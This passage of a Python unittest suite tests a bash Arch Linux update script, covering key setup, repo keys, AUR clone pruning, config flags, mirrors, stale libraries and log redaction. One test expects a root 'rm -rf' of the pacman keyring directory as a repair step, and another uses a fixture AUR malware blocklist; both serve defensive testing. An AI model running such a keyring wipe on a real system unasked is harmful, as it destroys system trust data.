        super().setUp()
        (self.home / ".ssh").mkdir()
        (self.home / ".ssh/id_ed25519").write_text("k")
        self.mock("ssh", 'echo "Permission denied (publickey)." >&2; exit 255')
        self.mock("gh", 'printf "%s\\n" "gh $*" >> "$CALLS"; exit 0')

    def test_missing_pub_is_recreated(self):
        self.mock("ssh-keygen", '[[ " $* " == *" -P  "* ]] || exit 9; echo "ssh-ed25519 AAAArecreated me"')
        r = self.shell('setup_ssh_key; echo DONE')
        self.assertIn("DONE", r.stdout, r.stdout + r.stderr)
        self.assertIn("AAAArecreated", (self.home / ".ssh/id_ed25519.pub").read_text())

    def test_unrecoverable_pub_warns_instead_of_aborting(self):
        self.mock("ssh-keygen", "exit 1")
        r = self.shell('setup_ssh_key; echo DONE; print_recap')
        self.assertIn("DONE", r.stdout, r.stdout + r.stderr)
        self.assertIn("id_ed25519.pub missing", r.stdout)
        self.assertFalse((self.home / ".ssh/id_ed25519.pub").exists())


class SurfaceKeyTests(FixtureCase):
    def test_failed_download_is_recorded_not_fatal(self):
        self.mock("curl", "exit 22")
        # Every key but the Surface one is in the keyring.
        self.mock("sudo", 'cat >/dev/null 2>&1; printf "%s\\n" "sudo $*" >> "$CALLS"; [[ "$*" != *"--list-keys 56C464BAAC421453"* ]]')
        r = self.shell('_needs_run() { return 0; }; _keyrings_ok() { return 1; }; _has_feature() { [[ $1 == linux-surface ]]; }\n'
                       'reset_keyrings; echo DONE; [[ -f $STAMP_DIR/keyrings ]] && echo STAMPED; print_recap')
        self.assertIn("DONE", r.stdout, r.stdout + r.stderr)
        self.assertNotIn("STAMPED", r.stdout)
        self.assertIn("could not trust repo key 56C464BAAC421453", r.stdout.split("▶ Report")[-1], r.stdout)
        self.assertNotIn("--recv-keys 56C464BAAC421453", Path(self.env["CALLS"]).read_text())   # own URL, no keyserver

    def test_repo_key_needed_only_where_the_repo_or_its_feature_is(self):
        conf = self.root / "pacman.conf"
        conf.write_text("[core]\n")
        self.env["SYSUP_PACMAN_CONF"] = str(conf)
        r = self.shell('_active_repo_keys')
        self.assertEqual(r.stdout, "F3B607488DB35A47\n", r.stderr)
        conf.write_text("[core]\n[linux-surface]\n")
        r = self.shell('_active_repo_keys')
        self.assertIn("56C464BAAC421453 https://", r.stdout, r.stderr)


class AurClonePruneTests(FixtureCase):
    def test_prunes_only_clones_with_no_installed_pkgname(self):
        clone = self.home / ".cache/paru/clone"
        for d, srcinfo in {"kept-split": "pkgbase = kept-split\n\tpkgname = other\n\tpkgname = kept-a\n",
                           "gone": "pkgbase = gone\n\tpkgname = gone\n",
                           "no-srcinfo-kept": None, "no-srcinfo-gone": None}.items():
            (clone / d).mkdir(parents=True)
            if srcinfo:
                (clone / d / ".SRCINFO").write_text(srcinfo)
        self.mock("pacman", 'printf "kept-a\\nno-srcinfo-kept\\n"')
        r = self.shell(f'_prune_aur_clones "{clone}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(sorted(p.name for p in clone.iterdir()), ["kept-split", "no-srcinfo-kept"])
        self.assertIn("gone  no-srcinfo-gone", r.stdout)

    def test_listed_but_uninstalled_clone_is_kept(self):
        """A failed first build is listed, not installed: its sources wait for the retry."""
        clone = self.home / ".cache/paru/clone"
        for d in ("new-pkg", "stale"):
            (clone / d).mkdir(parents=True)
        self.plan("paru-install.list", "# heading\nnew-pkg\n")
        self.mock("pacman", "echo base")
        r = self.shell(f'_prune_aur_clones "{clone}"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(sorted(p.name for p in clone.iterdir()), ["new-pkg"])

    def test_pacman_failure_deletes_nothing(self):
        clone = self.home / ".cache/paru/clone"
        (clone / "x").mkdir(parents=True)
        self.mock("pacman", "exit 1")
        r = self.shell(f'_prune_aur_clones "{clone}" || echo FAILED')
        self.assertIn("FAILED", r.stdout)
        self.assertTrue((clone / "x").exists())


class ConfigFlagTests(FixtureCase):
    """--profile / --pkg / --status / --skip-once against a fixture repo."""

    def setUp(self):
        super().setUp()
        repo = self.home / "Projects/dots"
        (repo / "profiles").mkdir(parents=True)
        (repo / "dotsets/mine/fish").mkdir(parents=True)
        (repo / "system.toml").write_text('[paru]\ninstall = [\n    "a",  # keep\n]\n')
        (repo / "profiles/desktop.toml").write_text('hostname = "desktop"\napps = "full"\n')
        for d, f in (("apps", "full"), ("apps", "light"), ("desktops", "niri"), ("desktops", "kde")):
            (repo / d).mkdir(exist_ok=True)
            (repo / d / f"{f}.toml").write_text('dotset = "mine"\n' if d == "apps" else "")
        self.cfg = self.root / "cfg.toml"
        self.env["SYSUP_CONFIG"] = str(self.cfg)
        self.env.pop("SYSUP_PLAN_DIR")
        self.mock("flatpak", "exit 1")

    def test_profile_writes_config(self):
        r = self.cli("--profile", "desktop", "--dotset", "none")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn('profile = "desktop"', self.cfg.read_text())
        self.assertIn('dotset = "none"', self.cfg.read_text())
        self.assertNotEqual(self.cli("--profile", "nope").returncode, 0)
        for args, want in ((("--apps", "light"), 'apps = "light"'), (("--desktop", "niri,kde"), 'desktops = ["niri", "kde"]'),
                           (("--desktop", "kde"), 'desktops = ["niri", "kde"]')):
            r = self.cli(*args)
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            self.assertIn(want, self.cfg.read_text())
        for args in (("--apps", "nope"), ("--desktop", "gnome"), ("--desktop",), ("--feature", "kde", "on")):
            self.assertNotEqual(self.cli(*args).returncode, 0)

    def test_pkg_targets(self):
        self.assertEqual(self.cli("--pkg", "shared", "newpkg").returncode, 0)
        self.assertIn('"newpkg"', (self.home / "Projects/dots/system.toml").read_text())
        self.assertIn("# keep", (self.home / "Projects/dots/system.toml").read_text())
        r = self.cli("--pkg", "ignore", "x", "com.example.App")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        text = self.cfg.read_text()
        self.assertIn('paru = ["x"]', text)
        self.assertIn('flatpak = ["com.example.App"]', text)
        for where, files in (("machine", ["profiles/desktop"]), ("apps", ["apps/full"]),   # hostname desktop
                             ("all-apps", ["apps/full", "apps/light"])):
            r = self.cli("--pkg", where, f"new-{where}")
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            for f in files:
                self.assertIn(f'"new-{where}"', (self.home / f"Projects/dots/{f}.toml").read_text())
        self.assertNotIn("new-apps", (self.home / "Projects/dots/apps/light.toml").read_text())
        self.assertNotEqual(self.cli("--pkg", "bogus", "x").returncode, 0)

    def test_pkg_desktop_goes_to_the_desktop_list(self):
        niri = self.home / "Projects/dots/desktops/niri.toml"
        r = self.cli("--pkg", "desktop", "bar")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn('"bar"', niri.read_text())
        self.cfg.write_text('desktops = ["niri", "kde"]\n')
        r = self.cli("--pkg", "desktop", "bar2")                       # two desktops, nobody to ask
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("several desktops (niri kde)", r.stdout + r.stderr)
        r = self.shell('_fix_tty() { return 0; }; _pkg_cmd desktop bar2 <<< kde')
        self.assertIn('"bar2"', (niri.parent / "kde.toml").read_text(), r.stdout + r.stderr)
        self.assertNotEqual(self.shell('_fix_tty() { return 0; }; _pkg_cmd desktop bar3 <<< gnome').returncode, 0)

    def test_pkg_refuses_unknown_and_blocklisted_names(self):
        defs = self.home / ".local/share/aur-malware-check/data/campaigns/x"
        defs.mkdir(parents=True)
        (defs / "packages.txt").write_text("evil-bin\n")
        self.mock("paru", '#si\ncase "$3" in typo) echo "error: package \'typo\' was not found" >&2; exit 1 ;;'
                          ' offline) echo "error sending request" >&2; exit 1 ;; esac')
        self.mock("flatpak", 'case "$*" in *com.no.App) echo "error: Can\'t find ref com.no.App" >&2; exit 1 ;; info*) exit 1 ;; esac')
        r = self.cli("--pkg", "local", "typo", "evil-bin", "com.no.App", "good", "offline", "com.ok.App")
        out = r.stdout + r.stderr
        self.assertNotEqual(r.returncode, 0)
        for text in ("typo: not in the repos or the AUR", "evil-bin: on the malware blocklist", "com.no.App: not on Flathub",
                     "offline: could not be looked up, added unchecked"):
            self.assertIn(text, out)
        cfg = self.cfg.read_text()
        self.assertIn('add = ["good", "offline"]', cfg)
        self.assertIn('add = ["com.ok.App"]', cfg)
        self.assertEqual(self.cli("--pkg", "remove", "typo").returncode, 0)   # taking away needs no lookup
        self.assertNotIn("now commit", self.cli("--pkg", "shared", "typo").stdout)

    def test_pkg_profile_without_profile_writes_nothing(self):
        self.env["HOSTNAME"] = "unknown-host"
        before = (self.home / "Projects/dots/profiles/desktop.toml").read_text()
        r = self.cli("--pkg", "machine", "y")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("sysup --profile", r.stdout + r.stderr)
        self.assertEqual((self.home / "Projects/dots/profiles/desktop.toml").read_text(), before)

    def test_status_and_skip_once(self):
        self.assertEqual(self.cli("--skip-once", "fish").returncode, 0)
        r = self.cli("--status")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("this PC:\n  machine   desktop  the hardware: profiles/desktop.toml\n  apps      full     the app set", r.stdout)
        self.assertRegex(r.stdout, r"fish +skipped")
        self.assertNotEqual(self.cli("--skip-once", "audit").returncode, 0)

    def test_actions_stamp_only_ok_one_time_actions(self):
        r = self.shell('_RESULT_NAMES=(action:services action:fish action:audit)\n'
                       '_RESULT_STATES=(ok fail ok)\n_stamp_once')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        text = self.cfg.read_text()
        self.assertRegex(text, r'"?services"? = \d{4}-\d\d-\d\d')
        self.assertNotIn("fish", text)
        self.assertNotIn("audit", text)



class ScriptReviewTests(FixtureCase):
    """Whole-script review, 2026-12-14: one failed command must not end the run."""

    def mirrors(self, sudo):
        self.mock("rate-mirrors", 'while [[ "$1" != --save ]]; do shift; done; echo "Server = https://m/\\$repo/\\$arch/x" > "$2"')
        (self.bin / "env").symlink_to("/usr/bin/env")
        self.mock("sudo", sudo)
        return self.shell('mkdir -p "$STAMP_DIR"; refresh_mirrors; echo NEXT; printf "%s\\n" "${_RESULT_STATES[@]}"; '
                          '[[ -f "$STAMP_DIR/mirrors" ]] && echo STAMP')

    def test_failed_sync_after_mirror_ranking_continues_unstamped(self):
        r = self.mirrors('[[ "$*" == *"pacman -Syy"* ]] && exit 1; exit 0')
        self.assertIn("NEXT\nfail", r.stdout, r.stderr)
        self.assertNotIn("STAMP", r.stdout)

    def test_cachyos_lists_get_their_own_architecture(self):
        out = self.root / "lists"
        out.mkdir()
        # `install` copies SRC to OUT/<name>; the .sysup-new staging suffix is dropped (the later mv is a no-op).
        r = self.mirrors(f'[[ "$1" == install ]] && {{ f=$(basename "${{@: -1}}"); cat "${{@: -2:1}}" > "{out}/${{f%.sysup-new}}"; }}; exit 0')
        self.assertIn("STAMP", r.stdout, r.stderr)
        self.assertIn("/$arch_v3/", (out / "cachyos-v3-mirrorlist").read_text())
        self.assertIn("/$arch_v4/", (out / "cachyos-v4-mirrorlist").read_text())
        self.assertIn("/$arch/", (out / "cachyos-mirrorlist").read_text())

    def test_stamp_from_the_future_does_not_block_a_step(self):
        (self.bin / "touch").symlink_to("/usr/bin/touch")
        r = self.shell('mkdir -p "$STAMP_DIR"; touch -d "+10 days" "$STAMP_DIR/x"; _needs_run x && echo DUE\n'
                       'touch "$STAMP_DIR/y"; _needs_run y || echo FRESH')
        self.assertEqual(r.stdout, "DUE\nFRESH\n", r.stderr)

    def test_paru_comes_from_the_repos_when_they_have_it(self):
        (self.bin / "paru").unlink()
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 0')
        r = self.shell("install_paru")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("pacman -S --needed --noconfirm paru", calls)
        self.assertNotIn("git clone", calls)

    def test_surface_repo_waits_for_its_key(self):
        """A keyrings step younger than 48 h skipped the key: the repo's packages were refused."""
        conf = self.root / "pacman.conf"   # not /etc/pacman.conf: on the Surface it has the repo already
        conf.write_text("[core]\n")
        self.env["SYSUP_PACMAN_CONF"] = str(conf)
        # A key is listed once --add got one.
        self.mock("sudo", '''printf "%s\\n" "sudo $*" >> "$CALLS"
[[ "$*" == *--add* ]] && { [[ -n "$(cat)" ]] && : > "$CALLS.added"; exit 0; }
[[ "$*" == *--list-keys* && ! -f "$CALLS.added" ]] && exit 1
exit 0''')
        body = '_has_feature() { [[ $1 == linux-surface ]]; }; setup_linux_surface_repo; echo NEXT'
        self.mock("pacman-key", "exit 1")
        self.mock("curl", "echo KEY")
        r = self.shell(body)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("--lsign-key 56C464BAAC421453", calls, r.stdout + r.stderr + calls)
        self.assertLess(calls.index("--lsign-key 56C464BAAC421453"), calls.index(f"tee -a {conf}"))
        self.assertIn("NEXT", r.stdout, r.stderr)
        Path(self.env["CALLS"]).unlink()
        Path(self.env["CALLS"] + ".added").unlink()
        self.mock("curl", "exit 22")
        r = self.shell(body)
        self.assertIn("NEXT", r.stdout, r.stderr)
        self.assertNotIn("tee -a", Path(self.env["CALLS"]).read_text())

    def test_good_keyring_is_left_alone(self):
        """Every 48 h the keyring was deleted and downloaded again, also on a bad connection."""
        rings = self.root / "rings"
        rings.mkdir()
        (rings / "archlinux-trusted").write_text("AAAA:4:\n")
        self.env["SYSUP_KEYRINGS"] = str(rings)
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exit 0')
        run = 'mkdir -p "$STAMP_DIR"; rm -f "$STAMP_DIR/keyrings"; reset_keyrings; [[ -f "$STAMP_DIR/keyrings" ]] && echo STAMP'
        self.mock("pacman-key", 'echo "uid           [  full  ] x"')
        self.assertIn("STAMP", self.shell(run).stdout)
        self.assertFalse(Path(self.env["CALLS"]).exists())
        # A key without trust: repaired, not deleted.
        self.mock("pacman-key", '[[ "$2" == AAAA ]] && t=unknown || t=full; echo "uid  [ $t ] x"')
        self.assertIn("STAMP", self.shell(run).stdout)
        calls = Path(self.env["CALLS"]).read_text()
        self.assertIn("--populate", calls)
        self.assertNotIn("rm -rf", calls)
        # pacman-key can't work with it: created again.
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; [[ "$*" != *--init ]] || [[ -e "$HOME/wiped" ]] || exit 1\n'
                          '[[ "$1" != rm ]] || : > "$HOME/wiped"')
        self.assertIn("STAMP", self.shell(run).stdout)
        self.assertIn("rm -rf /etc/pacman.d/gnupg/", Path(self.env["CALLS"]).read_text())

    def test_reboot_is_asked_when_the_running_kernel_is_gone(self):
        self.mock("uname", "echo 6.1-old")
        self.env["SYSUP_MODULES"] = str(self.root / "modules")
        self.assertIn("reboot needed: the running kernel (6.1-old)", self.shell("print_recap").stdout)
        (self.root / "modules/6.1-old").mkdir(parents=True)
        self.assertNotIn("reboot", self.shell("print_recap").stdout)

    def test_options_without_effect_are_named(self):
        every = "CLEAN=true DEEP=true REBUILD=true LAUNCHERS=true STOW_ADOPT=true; "
        for action, want in (("--check", "--clean --rebuild --launchers --adopt"), ("--update", "--deep"), ("--yes", "--deep --rebuild"),
                             ("--actions; SYSUP_ACTIONS=fish", "--clean --deep --rebuild --launchers"),
                             ("--actions; SYSUP_ACTIONS=install,dotfiles", "--deep --rebuild")):
            r = self.shell(f"{every}ACTION={action}; _warn_unused_options; echo \"[${{WARNINGS[*]##*: }}]\"")
            self.assertIn(f"[{want}]", r.stdout, action + r.stderr)
        self.assertEqual(self.shell("ACTION=--check; _warn_unused_options").stdout, "")

    def test_snapper_failure_is_recorded(self):
        if Path("/etc/snapper/configs/root").exists():
            self.skipTest("snapper is configured on this PC")
        self.mock("sudo", "exit 1")
        r = self.shell('setup_snapper; echo "NEXT ${_RESULT_STATES[*]}"')
        self.assertIn("NEXT fail", r.stdout, r.stderr)

    def test_automount_never_offers_encrypted_or_raid_members(self):
        self.mock("lsblk", """
case "$*" in
    '-rno NAME,MOUNTPOINT') echo 'a ' ;;
    '-Pno NAME,FSTYPE,LABEL,UUID')
        for t in crypto_LUKS LVM2_member linux_raid_member BitLocker; do echo "NAME=\\"a\\" FSTYPE=\\"$t\\" LABEL=\\"\\" UUID=\\"sysup-test-$t\\""; done ;;
esac
""")
        r = self.shell('_confirm() { echo "OFFERED $1"; return 1; }; automount_disks')
        self.assertIn("no eligible partitions", r.stdout, r.stderr)
        self.assertNotIn("OFFERED", r.stdout)


class MaintenanceCheckTests(FixtureCase):
    """Arch wiki System maintenance items (2026-12-22): news, replaced libraries, journal, ~/.cache."""

    def test_arch_news_shows_new_posts_and_moves_the_stamp(self):
        now = int(time.time())
        def item(t, title):
            return (f"<item><title>{title}</title><link>https://archlinux.org/news/{t}/</link>"
                    f"<pubDate>{time.strftime('%a, %d %b %Y %H:%M:%S +0000', time.gmtime(t))}</pubDate></item>")
        rss = f"<rss><channel>{item(now - 86400, 'Manual step needed')}{item(now - 40 * 86400, 'Old post')}</channel></rss>"
        (self.root / "rss").write_text(rss)
        self.mock("curl", f'cat "{self.root}/rss"')
        self.env["SYSUP_NEWS_URL"] = "https://archlinux.org/feeds/news/"
        r = self.shell('mkdir -p "$STAMP_DIR"; _NEWS_STOP=false; _arch_news; echo "STOP=$_NEWS_STOP"; cat "$STAMP_DIR/arch-news"')
        self.assertIn("Manual step needed", r.stdout, r.stdout + r.stderr)
        self.assertNotIn("Old post", r.stdout)                       # a first run shows the last 14 days
        self.assertIn("STOP=false", r.stdout)                        # no terminal: shown, not asked
        self.assertIn(str(now - 86400), r.stdout.splitlines()[-1])   # the stamp is the newest shown post
        r = self.shell('_NEWS_STOP=false; _arch_news')
        self.assertNotIn("Manual step needed", r.stdout)             # shown once

    def test_replaced_libraries_offer_services_and_name_apps(self):
        proc = self.root / "proc"
        for pid, cgroup, comm, path in (
                ("10", "0::/system.slice/cups.service", "cupsd", "/usr/lib/libssl.so.3 (deleted)"),
                ("11", "0::/system.slice/greetd.service", "greetd", "/usr/lib/libc.so.6 (deleted)"),
                ("12", "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-niri-x.scope", "telegram",
                 "/usr/lib/libQt6Core.so.6 (deleted)"),
                ("13", "0::/system.slice/fine.service", "fine", "/usr/lib/libc.so.6"),
                ("14", "0::/system.slice/memfd.service", "m", "/memfd:x (deleted)"),
                ("15", "0::/user.slice/user-1000.slice/user@1000.service/session.slice/niri.service", "niri",
                 "/usr/lib/libinput.so.10 (deleted)")):
            (proc / pid).mkdir(parents=True)
            (proc / pid / "maps").write_text(f"7f00-7f01 r-xp 00000000 00:1f 123 {path}\n")
            (proc / pid / "cgroup").write_text(cgroup + "\n")
            (proc / pid / "comm").write_text(comm + "\n")
        self.mock("sudo", "exit 1")
        self.env["SYSUP_PROC"] = str(proc)
        r = self.shell('check_stale_libs; printf "FIX:%s\\n" "${_FIXES[@]}"; echo ==; _stale_table; '
                       '_ask() { FIX_REPLY=y; }; _sc() { :; }; _fix_restart system:cups.service >/dev/null; echo ==; _stale_table')
        said, table, after = r.stdout.split("==\n")
        self.assertEqual(said, "FIX:restart\tsystem:cups.service\n", r.stderr)   # only the table is in the Report, by type (2026-12-24, user)
        self.assertEqual([l.strip() for l in table.splitlines()],
                         ["still running with old libraries (4), to fix all of them: reboot", "cups  niri  greetd  telegram"])
        self.assertNotIn("cups", after); self.assertIn("greetd", after)   # restarted: gone
        self.assertIn("FIX:restart\tsystem:cups.service\n", r.stdout)       # the only one offered
        for name in ("fine", "memfd"):
            self.assertNotIn(name, r.stdout)

    def test_stale_table_names_the_one_action_that_fixes_all(self):
        rows = {"app": "a\tapp\trestart the app", "svc": "s.service\tsystem\trestart the service",
                "user": "a.service\tuser\tlog out and in", "boot": "d.service\tsystem\treboot"}
        for keys, how, count in (("app", "restart the app", 1), ("svc", "restart the service", 1), ("app user", "log out and in", 1),
                                 ("app svc", "reboot", 2), ("app user boot", "reboot", 2)):   # "a" twice is one name
            stale = " ".join(f"$'{rows[k]}'" for k in keys.split())
            r = self.shell(f"_STALE=({stale}); _stale_table")
            self.assertEqual(r.stdout.splitlines()[0], f"still running with old libraries ({count}), to fix all of them: {how}", r.stderr)

    def test_stale_table_wraps_and_the_last_step_wins(self):
        f = self.root / "recap"
        r = self.shell(f'''COLUMNS=60; for s in one two; do ( _STALE_RAN=true; _offer_app_review() {{ :; }}
for i in 1 2 3 4 5 6; do _STALE+=("$s-app$i"$'\\t'app$'\\t'"restart the app"); done; SYSUP_RECAP_FILE="{f}"; print_recap ); done
_menu_recap "{f}"''')
        rows = r.stdout.split("(6), to fix all of them: restart the app\n")[1].splitlines()
        self.assertNotIn("one-app", r.stdout, r.stderr)
        self.assertEqual(r.stdout.count("two-app"), 6)
        self.assertTrue(rows[1].startswith(" " * 8 + "two-app") and all(len(l) <= 60 for l in rows[:3]), rows)

    def test_journal_errors_are_grouped_and_kept_out_of_the_report(self):
        self.mock("journalctl", 'printf "%s\\n" "usb 1-2: error -71" "usb 3-4: error -71" "wlan0: secret-ssid down" '
                  '"me : a password is required ; TTY=pts/1 ; COMMAND=/usr/bin/true" "me : a password is required ; TTY=pts/2 ; COMMAND=/usr/bin/id"')
        f = self.root / "recap"
        r = self.shell(f'''mkdir -p "$HOME/.cache/uv"; check_journal_errors; check_home_cache; echo ==; _offer_app_review() {{ :; }}
SYSUP_RECAP_FILE="{f}"; print_recap; unset SYSUP_RECAP_FILE; _menu_recap "{f}"''')
        said, report = r.stdout.split("==\n", 1)
        self.assertEqual(said, "")   # both only in the Report, after its heading (2026-12-28, user)
        self.assertRegex(report, r"(?s)Report.*Journal errors.*home cache \(~/\.cache\): .*uv \d+ MB")
        self.assertIn("── Journal errors since boot: 5", r.stdout, r.stdout + r.stderr)
        self.assertIn("2 usb N-N: error -N", r.stdout)
        self.assertIn("2 me: a password is required (sudo)\n", r.stdout)   # one row (2026-12-28, user)
        self.assertIn("── End of journal errors", r.stdout)
        log = self.root / "log"
        log.write_text("before\n" + r.stdout + "after\n")
        cut = subprocess.run(["sed", "/^── Journal errors/,/^── End of journal errors/d", str(log)],
                             capture_output=True, text=True).stdout
        self.assertNotIn("secret-ssid", cut)     # the same sed _send_report applies
        self.assertIn("after", cut)
        self.assertIn("/^── Journal errors/,/^── End of journal errors/d", SCRIPT.read_text())

    def test_upgrade_failure_says_what_it_means_and_what_to_do(self):
        for detail, want in (("sudo: timed out reading password (password not entered)", "not typed in time."),
                             ("failed to prepare transaction (could not satisfy dependencies)", "mirrors do not have yet."),
                             ("AUR build failed: foo-git", "keep their old version."),
                             ("something new", "lines above the summary")):
            r = self.shell(f'SYUU_FAIL_DETAIL="{detail}"; _record_upgrade_failure')
            self.assertIn(f"Full upgrade failed: {detail}. ", r.stdout, r.stdout + r.stderr)
            self.assertIn(want, r.stdout)

    def test_removed_arch_repositories_in_pacman_conf_are_named(self):
        conf = self.root / "pacman.conf"
        conf.write_text("[options]\n#[testing]\n[core]\nInclude = x\n[community]\nInclude = x\n  [staging]\n")
        self.env["SYSUP_PACMAN_CONF"] = str(conf)
        r = self.shell("check_old_repos")
        self.assertIn("removed ([community] [staging]);", r.stdout, r.stdout + r.stderr)   # commented [testing] is fine
        conf.write_text("[options]\n#[community]\n[extra]\n")
        self.assertIn("no removed Arch repositories", self.shell("check_old_repos").stdout)

    def test_unlisted_apps_are_in_the_app_review_one_step(self):
        for check, want in (("false", "UNINSTALL paru:go"), ("true", "done by the next Upgrade + install: go")):
            (self.home / "py").unlink(missing_ok=True)
            r = self.shell(f'''
_can_ask() {{ return 0; }}; _CHECK_ONLY={check}
_pkg_has() {{ [[ $1 == alacritty || $1 == go ]]; }}
_ask() {{ echo "ASK $1"; FIX_REPLY=y; }}
_py() {{ echo "PY $*" >> "$HOME/py"; }}
_uninstall_apps() {{ echo "UNINSTALL $*"; }}
fzf() {{ cat > "$HOME/shown"; _review_mark "$f" alacritty keep; _review_mark "$f" go remove; }}
_queue_fix unlisted alacritty; _queue_fix unlisted go
_offer_fixes; _offer_app_review''')
            out = r.stdout
            self.assertNotIn("ASK", out, out + r.stderr)                               # no question, one list
            self.assertIn("new  go  (in no package list)", (self.home / "shown").read_text())
            self.assertIn(want, out)
            py = (self.home / "py").read_text()
            self.assertIn("PY review-save", py)
            self.assertIn("PY add ignore paru alacritty", py)                        # k: stop asking
            self.assertEqual(check == "false", "UNINSTALL" in out)                   # a check uninstalls nothing

    def test_logs_lose_the_question_countdown(self):
        log = self.root / "log"
        log.write_text(":: Keep? \x1b7\x1b8\x1b[K(30s) \x1b8\x1b[K(29s) \x1b8\x1b[Ky    done (12s)\n")   # as _ask prints it
        self.shell(f'_clean_log "{log}"')
        self.assertEqual(log.read_text(), ":: Keep? y    done (12s)\n")

    def test_menu_run_ends_with_status_and_one_time_steps_to_do(self):
        # 2026-12-22, user: with every activity ticked the check's status showed before the whole update.
        f = self.root / "recap"
        r = self.shell(f'''
_offer_app_review() {{ :; }}; _warn_to_remove() {{ :; }}; _warn_reboot() {{ :; }}; _can_ask() {{ return 0; }}
_py() {{ case $1 in
    setup) printf 'ssh-key\tA\tL\tdone 2026-11-10\td\ngithub-login\tA\tL\tnever run\td\nfish\tA\tL\tnever run\td\n' ;;
    status) echo "STATUS TABLE $*" ;;
    report-rows) printf 'L\tcheck\t\tSystem check\nO\tgithub-login\tnever run\tLog in to GitHub\nO\tssh-key\tdone 2026-11-10\tCreate SSH key\n' ;;
esac; }}
SYSUP_RECAP_FILE="{f}"; _CHECK_ONLY=true; _ARGS="--check"; warn a >/dev/null; print_recap; echo CHECK-DONE
_CHECK_ONLY=false; WARNINGS=(); _ARGS="--update"; echo UPDATE-RUNS; print_recap
unset SYSUP_RECAP_FILE; _menu_recap "{f}"''')
        out = r.stdout
        self.assertNotIn("STATUS TABLE", out[:out.index("UPDATE-RUNS")], out + r.stderr)
        # 2026-12-23, user: this PC's status first, then the steps and their warnings.
        # One table, one-time actions and steps in the order they ran (2026-12-23, user).
        order = [out.index(w) for w in ("UPDATE-RUNS", "▶ Report", "STATUS TABLE status --no-once",
                                        "actions (sysup --actions ID):", "  ssh-key", "  github-login", "==> WARNING: a")]
        self.assertEqual(order, sorted(order), out)
        self.assertEqual(out.count("STATUS TABLE"), 1)
        self.assertNotIn("── Status", out)
        self.assertNotIn("one-time steps not done yet", out)   # the status table lists them
        r = self.shell(f'''_can_ask() {{ return 0; }}
_py() {{ [[ $1 == setup ]] && printf 'github-login\tA\tL\tnever run\td\n'; }}
_RESULT_NAMES=(action:update); _RESULT_STATES=(ok); _recap_table''')
        self.assertIn("one-time steps not done yet: github-login", r.stdout, r.stderr)

    def test_menu_summary_groups_warnings_by_step(self):
        f = self.root / "recap"
        r = self.shell(f'''
_offer_app_review() {{ :; }}; _warn_to_remove() {{ :; }}; _show_status() {{ :; }}; _warn_reboot() {{ :; }}
SYSUP_RECAP_FILE="{f}"; _ARGS="--check --deep"; warn a >/dev/null; warn b >/dev/null; print_recap
WARNINGS=(); _ARGS="--update"; warn b >/dev/null; warn c >/dev/null; print_recap
unset SYSUP_RECAP_FILE; _menu_recap "{f}"''')
        out = r.stdout[r.stdout.index("▶ Report"):]
        self.assertIn("  from sysup --check --deep:\n==> WARNING: a\n==> WARNING: b\n  from sysup --update:\n==> WARNING: c\n", out, r.stdout + r.stderr)
        self.assertEqual(out.count("==> WARNING: b"), 1)                       # b once
        r = self.shell(f'SYSUP_RECAP_FILE="{f}"; _ARGS="--check"; _offer_app_review() {{ :; }}; warn a >/dev/null; print_recap; unset SYSUP_RECAP_FILE; _menu_recap "{f}"')
        self.assertNotIn("from sysup", r.stdout)                              # one step: no heading

    def test_cleanup_space_prunes_only_dangling_docker_images(self):
        self.mock("docker", 'printf "%s\\n" "docker $*" >> "$CALLS"; [ "$1 $2" = "image prune" ] && echo "Total reclaimed space: 1.2GB"; exit 0')
        r = self.shell("_docker_prune")
        self.assertIn("dangling images removed (1.2GB)", r.stdout, r.stdout + r.stderr)
        calls = (self.root / "calls").read_text().splitlines()
        self.assertIn("docker image prune -f", calls)
        self.assertFalse([c for c in calls if " -a" in c or "system prune" in c])   # never named images
        self.mock("docker", 'printf "%s\\n" "docker $*" >> "$CALLS"; [ "$1" = info ] && exit 1; exit 0')
        (self.root / "calls").write_text("")
        r = self.shell("_docker_prune; echo rc=$?")
        self.assertIn("rc=0", r.stdout)
        self.assertNotIn("prune", (self.root / "calls").read_text())             # daemon down: nothing

    def test_home_cache_offers_only_the_safe_caches(self):
        for d in ("winetricks", "go-build", "BraveSoftware"):
            (self.home / ".cache" / d).mkdir(parents=True)
            (self.home / ".cache" / d / "f").write_text("x")
        self.env["SYSUP_CACHE_MIN_MB"] = "0"
        r = self.shell('check_home_cache; printf "FIX:%s\\n" "${_FIXES[@]}"; '
                       '_ask() { FIX_REPLY=y; }; _fix_cache "winetricks BraveSoftware"')
        self.assertIn("FIX:cache\twinetricks go-build", r.stdout, r.stdout + r.stderr)
        self.assertFalse((self.home / ".cache/winetricks").exists())
        self.assertTrue((self.home / ".cache/BraveSoftware").exists())      # never a cache outside the safe list
        self.assertTrue((self.home / ".cache/go-build").exists())          # not asked for


if __name__ == "__main__":
    unittest.main()


@unittest.skipUnless(shutil.which("fzf") and shutil.which("script") and shutil.which("curl"), "needs fzf, script, curl")
class ReviewTimerTests(unittest.TestCase):
    """The app review closes by itself when nobody presses a key (real fzf in a pseudo-terminal)."""

    def test_no_key_closes_the_list_and_saves_nothing(self):
        with tempfile.TemporaryDirectory() as d:
            drv, out, saved = Path(d) / "drv.sh", Path(d) / "out", Path(d) / "saved"
            drv.write_text(f"""source {shlex.quote(str(SCRIPT))}
_can_ask() {{ return 0; }}; _ASK_SECS=1; _SCORES_SHOWN=true
